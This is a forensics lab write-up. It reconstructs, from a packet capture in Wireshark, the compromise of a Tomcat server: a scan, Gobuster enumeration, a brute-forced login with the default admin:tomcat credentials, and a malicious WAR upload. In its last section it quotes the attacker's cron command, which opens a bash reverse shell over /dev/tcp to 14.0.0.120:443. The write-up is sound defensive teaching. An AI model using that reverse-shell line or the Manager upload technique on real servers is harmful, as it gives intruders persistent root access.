# Tomcat Takeover Lab – CyberDefenders

## Introduction

**Category:** Network Forensics

This lab involved investigating the compromise of an Apache Tomcat web server using a packet capture (`web server.pcap`) taken from the affected host. The objective was to reconstruct the full attack chain: from the initial port scan, through directory enumeration and a brute-force attack on the management interface, to the upload of a malicious application and the persistence mechanism the attacker left behind.

All analysis was carried out in Wireshark. The investigation followed the attack in chronological order, using each finding to narrow the filters for the next stage.

## Question 1 – Identifying the Scanning Source

![syn](syn.png)

Port scanning produces a large number of connection attempts, each beginning with a TCP SYN packet, so I filtered for SYN packets to see who was initiating connections:

```text
tcp.flags.syn == 1
```

The first few packets showed normal internal traffic between `10.0.0.x` hosts. From frame 1091 onwards, however, a single external address sent SYN packets to the web server `10.0.0.112` on a rapid sequence of different ports (256, 443, 199, 113, 25, 3306, 139, 22, 21, 5900 and more), all from the same source port and within the same millisecond. This pattern is characteristic of an automated SYN scan.

![ipv4stat](ipv4stat.png)

To confirm this, I opened **Statistics → IPv4 Statistics → All Addresses**. The same external host accounted for **93.06%** of all packets in the capture.

The scanning source was:

```text
14.0.0.120
```

## Question 2 – Determining the Attacker's Country

With the attacker's IP identified, I looked up its geolocation:

```bash
curl ipinfo.io/14.0.0.120
```

The address is registered in Guangzhou, Guangdong. The attacker's activity originated from:

```text
China
```

## Question 3 – Identifying the Admin Panel Port

![8080](8080.png)

Of the ports the scan found open, I needed to determine which one served the web server's admin panel. I filtered for HTTP traffic involving the attacker:

```text
http && ip.addr == 14.0.0.120
```

Every HTTP request from the attacker was directed to the same destination port, and the first requests retrieved Tomcat's default landing page resources such as `/tomcat.css` and `/tomcat.png`. Tomcat's default HTTP connector, which hosts both the application and the Manager admin interface, listens on:

```text
8080
```

## Question 4 – Identifying the Enumeration Tool

![gobuster](gobuster.png)

Shortly after loading the landing page, the attacker began issuing a large volume of requests for paths that did not exist. To identify the tool responsible, I filtered on the User-Agent header, which most tools set to their own name by default:

```text
http.user_agent
```

The first few requests carried a normal Firefox User-Agent, consistent with the attacker browsing the site manually. From frame 20089 onwards, the User-Agent changed to:

```text
gobuster/3.6
```

Gobuster is a directory and file brute-forcing tool that requests paths from a wordlist and records which ones exist. The enumeration tool was:

```text
gobuster
```

## Question 5 – Identifying the Admin Panel Directory

![timeline](timeline.png)

To see which paths Gobuster requested, I filtered on its User-Agent:

```text
http.user_agent == "gobuster/3.6"
```

The requests included common administrative paths such as `/admin`, `/admin-console`, `/host-manager` and `/manager`. Following the attacker's activity after the enumeration finished, the subsequent manual requests (now with a Firefox User-Agent) were all directed to the Tomcat Manager application.

The admin panel directory was:

```text
/manager
```

The Tomcat Manager allows authenticated users to deploy, start and stop web applications, which makes it a high-value target. Exposing it to the internet with weak credentials effectively grants code execution on the server.

## Question 6 – Identifying the Brute-Forced Credentials

![credentials](credentials.png)

The Tomcat Manager uses HTTP Basic Authentication, in which credentials are Base64-encoded and sent in the `Authorization` header of every request. To review the login attempts, I filtered the frames following the enumeration:

```text
frame.number > 20533 and frame.number < 20616 and http
```

The attacker submitted a series of authentication attempts against `/manager` in quick succession, with the server returning the same response to each, consistent with repeated failed logins. Frame 20571 contained the credentials that were accepted, after which the attacker went on to load pages from the Manager interface. Expanding the request headers, Wireshark decoded the `Authorization: Basic YWRtaW46dG9tY2F0` header to:

```text
admin:tomcat
```

`admin:tomcat` is one of the default credential pairs commonly used in Tomcat installations and is included in most brute-force wordlists. Basic Authentication sent over unencrypted HTTP also exposes the credentials to anyone able to capture the traffic.

## Question 7 – Identifying the Uploaded Malicious File

![imgupload](imgupload.png)

With access to the Manager, the attacker could deploy an application. Deployments are submitted through an HTTP POST, so I filtered for POST requests from the attacker:

```text
http.request.method == "POST" && ip.src == 14.0.0.120
```

A single request was returned, sent to `/manager/html/upload`. Expanding the multipart form data showed a file submitted in the `deployWar` field:

```text
JXQOZY.war
```

A WAR (Web Application Archive) is the standard packaging format for Java web applications. Uploading a WAR containing a JSP reverse shell is a well-known technique for turning Tomcat Manager access into command execution; the randomised file name is typical of payloads generated with tools such as `msfvenom`.

## Question 8 – Identifying the Reverse Shell Destination

![script](script.png)

To see what the attacker did after deploying the application, I followed the TCP stream of the resulting connection:

```text
tcp.stream eq 9461
```

The stream contained an interactive shell session. The attacker confirmed their privileges with `whoami`, which returned `root`, moved into `/tmp`, and then created a cron job:

```bash
echo "* * * * * /bin/bash -c 'bash -i >& /dev/tcp/14.0.0.120/443 0>&1'" > cron
crontab -i cron
crontab -l
```

This cron entry runs every minute and opens an interactive Bash shell redirected over TCP to the attacker's machine. If the connection is lost, it is re-established within a minute, giving the attacker persistent access. The callback destination was:

```text
14.0.0.120:443
```

Using port 443 is a deliberate choice: outbound traffic on the HTTPS port is rarely blocked by egress filtering and is less likely to stand out during monitoring.

## Conclusion

This lab traced a complete web server compromise from a single packet capture. The attacker scanned the server, identified Tomcat on port 8080, enumerated its directories with Gobuster, brute-forced the Manager with default credentials, deployed a malicious WAR file, and established persistence through a cron-based reverse shell running as root.

Each stage of the attack left distinct evidence in the traffic: SYN patterns for the scan, User-Agent strings for the tooling, 401 responses and Basic Authentication headers for the brute force, multipart form data for the upload, and plaintext shell commands in the final TCP stream. The investigation also highlighted several preventable weaknesses, namely the exposed management interface, default credentials and the lack of encryption on the admin panel.

Key skills developed in this lab:

- Identifying port scans through SYN packet analysis and IPv4 statistics
- Fingerprinting attacker tooling through HTTP User-Agent headers
- Reconstructing brute-force activity and decoding HTTP Basic Authentication
- Extracting uploaded file details from multipart form data
- Following TCP streams to recover attacker commands
- Recognising cron-based persistence and reverse shell techniques
